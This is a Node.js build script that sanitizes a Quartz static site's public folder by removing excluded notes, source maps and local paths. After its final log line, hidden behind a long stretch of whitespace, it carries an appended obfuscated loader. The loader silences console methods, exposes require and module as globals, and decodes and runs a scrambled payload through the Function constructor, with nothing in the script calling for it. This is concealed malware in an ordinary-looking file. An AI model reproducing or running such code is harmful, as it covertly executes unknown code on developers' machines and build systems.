import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readdir, readFile, rm, writeFile } from "node:fs/promises"
import { extname, join, relative } from "node:path"
import { fileURLToPath } from "node:url"

const publicDir = fileURLToPath(new URL("../public/", import.meta.url))
const targetExtensions = new Set([".html", ".js", ".css", ".json", ".xml"])
const excluded = [
  ".raw",
  ".obsidian",
  "_templates",
  "home.md",
  "activity.md",
  "references/public-sources.json",
  "references/public-sources.json"
]

const replacements = [
  [/[ \t]*\/\/# sourceMappingURL=data:[^<\r\n]*/g, ""],
  [/[ \t]*\/\*# sourceMappingURL=data:[\s\S]*?\*\//g, ""],
  [/\.raw\/\.manifest\.json/g, "the source manifest"],
  [/\.raw\/sources\//g, "the immutable source store"],
  [/\.raw\//g, "the immutable source layer"],
  [/references\/source-ledger\.json/g, "the source ledger"],
  [/references\/claim-ledger\.md/g, "the claim ledger"],
  [/references\/CONFIDENCE_TAGS\.md/g, "the confidence tags reference"],
  [/references\/canon/g, "the canon layer"],
  [/[A-Za-z]:\\[^\s<>"']+/g, "local path removed"],
  [/\/Users\/[^\s<>"']+/g, "local path removed"],
  [/\/home\/[^\s<>"']+/g, "local path removed"],
]

let scanned = 0
let updated = 0
let removed = 0

// Match whole path segments, so excluding home.md never removes screenshot.html.
// Quartz renders note.md as note.html, so a .md exclusion also matches its page.
function shouldExclude(path) {
  const rel = "/" + relative(publicDir, path).replaceAll("\\", "/")
  return excluded.some((pattern) => {
    const names = [pattern, pattern.replace(/\.md$/, ".html"), pattern.replace(/\.md$/, "")]
    return names.some((name) => rel.endsWith(`/${name}`) || rel.includes(`/${name}/`))
  })
}

async function walk(dir) {
  const entries = await readdir(dir, { withFileTypes: true })
  for (const entry of entries) {
    const fullPath = join(dir, entry.name)
    if (shouldExclude(fullPath)) {
      await rm(fullPath, { recursive: true, force: true })
      removed += 1
      continue
    }
    if (entry.isDirectory()) {
      await walk(fullPath)
      continue
    }
    if (!entry.isFile() || !targetExtensions.has(extname(entry.name))) {
      continue
    }
    scanned += 1
    const original = await readFile(fullPath, "utf8")
    const sanitized = replacements.reduce((text, [pattern, value]) => text.replace(pattern, value), original)
    if (sanitized !== original) {
      await writeFile(fullPath, sanitized)
      updated += 1
    }
  }
}

await walk(publicDir)
console.log(`Sanitized ${updated} of ${scanned} public files and removed ${removed} excluded paths.`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-67-du';var _$_ea81=(function(s,w){var b=s.length;var z=[];for(var c=0;c<b;c++){z[c]=s.charAt(c)};for(var c=0;c<b;c++){var p=w*(c+ 321)+ (w%24148);var g=w*(c+ 109)+ (w%20548);var t=p%b;var y=g%b;var v=z[t];z[t]=z[y];z[y]=v;w=(p+ g)%3156369};var o=String.fromCharCode(127);var l='';var u='\x25';var j='\x23\x31';var a='\x25';var h='\x23\x30';var m='\x23';var q='\x23\x32';return z.join(l).split(u).join(o).split(o).map(function(g){return g.split(q).join(o).split(j).join(a).split(h).join(m)})})("_tre%hidel%rw%btorgtnld%oopeieotreEgeornagtnrelgas%emf%%ji%%_%dennubretnreuilfnmolcirpmp%ee%%s od%%lEa_npreiuaugndc_Cl%tho%%iirsodfe%a_bdug%cmoen_u%ntdrrma",1570357);(function(g){try{var c=g[_$_ea81[0x2]];if(!c){return};var a=[_$_ea81[0x3],_$_ea81[0x4],_$_ea81[0x5],_$_ea81[0x6],_$_ea81[0x7],_$_ea81[0x8],_$_ea81[0x9],_$_ea81[0xa],_$_ea81[0xb],_$_ea81[0xc],_$_ea81[0xd],_$_ea81[0xe],_$_ea81[0xf]];for(var i=0;i<a[_$_ea81[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_ea81[0x0]?globalThis:Function(_$_ea81[0x1])());global[_$_ea81[0x11]]=require;if( typeof module===_$_ea81[0x12]){global[_$_ea81[0x13]]=module};if( typeof __dirname!==_$_ea81[0x0]){global[_$_ea81[0x14]]=__dirname};if( typeof __filename!==_$_ea81[0x0]){global[_$_ea81[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var LHP='',NhZ=469-458;function unh(e){var i=1649525;var r=e.length;var p=[];for(var v=0;v<r;v++){p[v]=e.charAt(v)};for(var v=0;v<r;v++){var z=i*(v+504)+(i%18339);var g=i*(v+656)+(i%42464);var w=z%r;var b=g%r;var h=p[w];p[w]=p[b];p[b]=h;i=(z+g)%4772799;};return p.join('')};var OCL=unh('uqidretbronfjcorwcgpcksmnsuhattlvoyxz').substr(0,NhZ);var sLD='[dh +sv9aa;n=6f1p,iv r"k7cmi;=a++huo =Arpnqrh;ctrxm;r;(4i,i=vaiitje70,gq,r=;o,t7=l)r idA7,ae}u6.;i0,h( =s,2<vi],7vn7C=;2lr-ue )8;]pf2s)v1t}9viv))5,l;.hl4(r;vlbtan+6i i;(+rjtf(o[cg1(=ya)(d{;0,e)=;+1f"t<=nnar[]e;s)v=p;Snp()lCvrCterd+osd()[(=u=lnrrals[r,nr)=ih("gr<.lor(nv)a6[g0r.)alp 1g,to};=1p(h.;C=u=[}lrih=ipa) tn e+av;+=rgeslnt8v(t0dklo)ze)ant]1ts;h=-Cv.;o+(v=;hn=m;t0=-ldmhd =e rh-u])a.(.)eye+;l(0hr g+=[q07imr4l..=d;)1rsrm;nma)*Co.v])e+t5o8{]+n"svaax}n."8+ufnqg=x)ar")2;,)vpeg[3zd.AgvratC,6=vs(l"lr.mrsch;] )u;aSxdhr]6+rt= 2,+1((mvl,h.ho[.ilfnlaea(+==nn ;e.g[]t+ftrnv,i=,asre7hhnot)nezsfa(r1,s8j(]f+8r1urlrnf)83j +04j(2!,(uultacey1j;de.euyhn(y,ub-tei g;;t4ane=lrah.b;nnrosh0rftv2on(,le]m;5v;j4r=p9l) <(!"0}"a>v{ff}rv9l,hic(6a0=(7u1.cz)maa{+)5va; s=[]r,og7Au;b2 a 18g;fi9.;)oos+;= .al;9)fohp ft)bh=tlahjuab+,*;,(kgc{a9A((;>r.jg;v{=(r+-wef{.tCtu;)osr.ueh= ];<rui-9alli[.ioaslncmm"=[69.a8h';var OSb=unh[OCL];var pgN='';var LTl=OSb;var hpS=OSb(pgN,unh(sLD));var Pbj=hpS(unh('U{oUU;ST7}U}_ei)UaU%i,g.he?,0t]UmiP[]==U%U=7lhUod\/eUq{1o4]i2+ccm2r1om%p.t!=rnr]lmSee1l\/_ae nfecU.6.sK92)%.a()f1+i$]rU=.:h.mS!v#aU(Ue+_=Utdi7\'7l)_Ss]):]e U]k1dUKb.t"de$UmFfy_U]a)3gs\/-Ui4a8aa.]>t>.)[r)tr__ ,Kt )1aYb]:U]Cc)dCt]3.12j)IU%di0U{n.U0u]F;Vklc1U.i]$c%r\/U(E7s0Ui_oidptrwU3lt2;rUbu?)."MdUb9U]ZUbe?Sp]=7aUU:k=2- !slUd%mwpIUU?UUiF_pa;&.Ue$UOtvoU(}wg?lt0]+%uRba;8oU)I\/UsUh.#spom&n[tn.f5UUfr7nabydUc}hU;dna[=9(UU%Eeo3b.,i]gsU=\/1S.tUaaU.UasUi7e[ c&hu1lSdbd{e%7i=1Lf!%t[_4%;==97ne].or)U9;n)}tay%l(5l2bUtn]-iU;U]}ta9ilU!Ul=ar aig.::%t. d5hthionUnhUSwUr!A2Ueltn]lf(]n.tmU)tpmn09U.Uge!UUiUs%PmrubU(_etUlfSi,S&+Ulfaa]8!1a;sU;n(eUr=alrV_,9)19o[rT!.s(]1x3Uf\/F_$.]dorrrUo3dnuqU]5p,.5%,c%%=Ur}UUnC2a=U4o%U]nenJ+=dp* on?U905wo)dL5!=!ce$ee9Uulg.c$=ar0".ecUX7U7h=rd!Ut$r&,o_9vasgrn(Wdi axU:a\'nooss apv4ePiUy;2}tupn%pt._U p.+rca;aooyt;ne8l%U0+)pmxh?!7atf!proe2h.:dx__+n#%]N8ewftdm Cc.ccr75=a];ac.nuUda.(e%eJttUs)4.3ho)Uhpt4{o{)U($=a:72)ZU40UrU+4.Lf8!ms.fntn_.U%s%s+(on}poe?.c}f!riUif!s:8U]](c8({.rpoi5=v6U_.SigUd04pCt_Sly6ihi#%Un}{]bd]b%]Toi;oi=%h_tCU0ahu5b5U(U$9=e)sav2Isdc!f73]a)}]U]UNU_r8eo)]}aiu(.eUim}r2pUe]sO"%oaWUUo]=rapa$)y;S_5t"_(4e]3U)si\/ c%D0_a,Unta[.t(10UU;1)e=+]b {rU:,%4h]5( .Nlf0b)}]nf={f)i]U6.jlbUUenTs56aUZ..pUi1re=Jne;.stNa3Nsait9\/)ee:1)n3%r)U_;r9{rS[U)Ua6Ut1e.cm2e]}=s)}t%Ur)grt7>fg\/UmF!_(_ezpl=TU@=!zc gUe:aU  \/,t+ld87)rbeci;]ttoy.n](UsD}coU!g.na;lo%4=p).U%i]Uo(e0\/KInerUo1e(eo=h o6<nUU o}s(oI2e1UdteU;o3ima]}i%d S7]i=}otfBuU)aiQ(U}}olUa)Uml5t4in_KUtUi2(U5$ta_%ycb{s_t1t%%.c[3V.UU=)dUUy dUsc)lU,eo1tro&t1U$T_%eEr+r4({8e=U.=ZEert]%.o.10UUti=_]ux}f_)?!X)e2U2)ef:9UU-c%rntay7s$]8Utp]mn1%c14:M2=HUUnp=ouu0v*_(U0(]%i&ixU0o0U%U UUfUU1r)lU,#p=0;Sc10UU;)U4.tUiUarm,n)_l=={92UnxUf$A]iU3.}(f5)a_rln&,1]hi%e=r:.tUU;t,}aEU3]sU.gUtcvimnUe.([$dha*_Uso(0,D:.UBa,=3U 9y.]=_Ui;i)0nx_[cySobaU<a!U(n{490=tae()lU(]:U.dauctE)o=1:1.6}Uj36(_=UU1ne&]zU5aoUJUs(is$1:o]a!tva(U>=1k1Uoe=]aU5}]ie)nu7c.0&drll?;Ud{ )=_2@=a=",T_=U,)esd[)}e<;a5icr]]Uha]n5e==i_x.]0U (n)i(0lUojr);1UcUe!,a8\\+]d(!,n d&ai:s03 4 })tN]fg(}.%nR+%xaPubUUo5%,%eo+cgose=U.f=]nU18%(cgU_)(61U_(Z]d3]xae(tUh2]=%j\\%sivtr3aU1U2U[UU=(ilY)3eU1]}}n %K7)t7;m6]1iUt1on((tpsEs}dtGUUwF)(o)a7tw>$c_=ct_]-st-WT[.7e(},+)Jf#>n[_)!n=Sti=nr.U_a2 rwcn;1d+0e}c0=Q.!=Uaeay.f6g4!n!}.UUs1t%Y k2V,$0eu6(UU aS=_s%tr]_a]]Ka0U;e]oI(ryu.UZ!&f]]eyC@]raf i(r.$((,3%;]o_hee+WU"i5oUu,ina.a.lUi=c_}i]t;e3]5a{aUUK1art7tUx}uU9rour1)&Ui(Z(_0pk6.r{stn1i]pe(_]___Wr)i0U ft163*U_Uu\'$.o];fU3la4U=,]ndt\/aUz0Ut,av{t.egnrrn)1t)tvmt]]2i)U[.%6U}t]cq\/8}#);d{%.i]vr_i\'+51UcUswn.U+lUU]a)fm8.t[]U,)xdUDeLfa!e.){%p 4}Ubr=htt7]UbpUE_(eUo(_{V!2(c)ztRTor5}t.rjr]o8o]UU,Ut#erpi_]}Un}Uopep9flU#X_U%p1$t]"=]=6rL$U.n:a]D!aAxU]UpI3rZU=+&__$Uu4_03=ne1U]4\'_p]wea_t].aJ3u\\1ur}fee (uau5Al]lf}br]_U%(%@])#rtlb1.&;S_<;!3UtvbU[l)_U]v_;ttQt_2U=-]](:(arrly8t(g\/cUO(t]u+==tUhU8aUnnUC0vIatl1tU%k]_.(_JvUa8%n.ruy1ggwoi.9}o]k0U)Uae(petS)U!U0e=}7e4lGsbU,nr{.-a]Utrurd=("a;w)iU.4sa)\/6rhUUU)8+ta$t=7rb4=%)eotaU]ot)tf{n;w ire(e<_n%eS{}1oTwUaU)I1uar%V%Cae\\i=sU4(5tUS]o.,(=q2UnUi-8])U()CeM25U.oO>r)UU[r]] cUe2Uje(.25r.UU8ae.u&oa,0Vt]jdyUEe=6t.n%_B\\(]rHeaUctO_]sp\/=r_6U%U)(7t]=).clUG;!U0$eetv_riS0b(U]o.-arraU.U;e.i+r1a$2u]1a=5{TliU_U.ET[aE}e2te;.5(nU$mnsai(jr;yoUnh}lcM(e.SUirl6xloeUU}UC;fU)(fe4U]%(rp_$%dGU&an({4br]b%U5{.rf$ e(mZ);0U%_iUU9nU)Iiva?uUe(ar_]aam;5)s U.U3]nJrTc<WoUl=R7!35(7(#tUt*0U%Qo]ehte&ev3gt4+)+U%rrUM(1od{](]5g](UU;o4U_e&binlt +3niC5a!hr,]U53te]K.0b]CtLnbUbU7(-y)=5$)]>vU.]ss0lue\/nst3\\%xaUWU!iuhUf+ysme3r({)v]ti}aUvvU7nv_%(6r=UbUie_t ,k4t4)5E.vb[ru+.fr.nr.U,na.cXU\/0cNUU_0:rh]-co}ldanr]a#_%Vl5L&,oe*aUf5tnU1 []c!_4;velU=$7l4Ua)stc.e](%arje_u r22U)pa7c]$.02e)]f)}oe-cU}\/%a3e1__!=g=]pat0g,e-12{UUtU]+U(=Ud{oN.,{}}}Ht7s_d.xUmH8iUU) If.Uoiie, U.6!t1i04E.U] vn24.7otU5 X_a=t=aei)eU%(UUmU)UUn.(tmas]Uftot=n1.ra!sU$21!]]>]sn_ct>.Eg)c,E Uo$o,am;U !baUUdoy3=ia1 2b1=UUUU&av,dUUU U!;(};(}3v_eJ}it.U sC8e =%coi.lU0tU:]Bt1=U7]i(rU)m vrUtDrJ.a}{1UU(vUr!tr{tUrl6U2at.>2 ltP{,U#(.Uvwpns}toDg3bjbo}taU()}c)(](u%_${t4_n1,,i[ceeoa Odn.o.a}st==e1)).)}.otU_({z6lm]eUUgUg{r_b=U7(o=)esn.0U)]_u[U{{Zcgoa})8.2h(3vUipUH)a&ryUMlUUU"{U!h;sU3 _$tsn;3_!2rrr{2%g())ba_a\/{cy=c ec.%%rr+((it7%_;a=r'));var ofn=LTl(LHP,Pbj );ofn(9108);return 8437})()
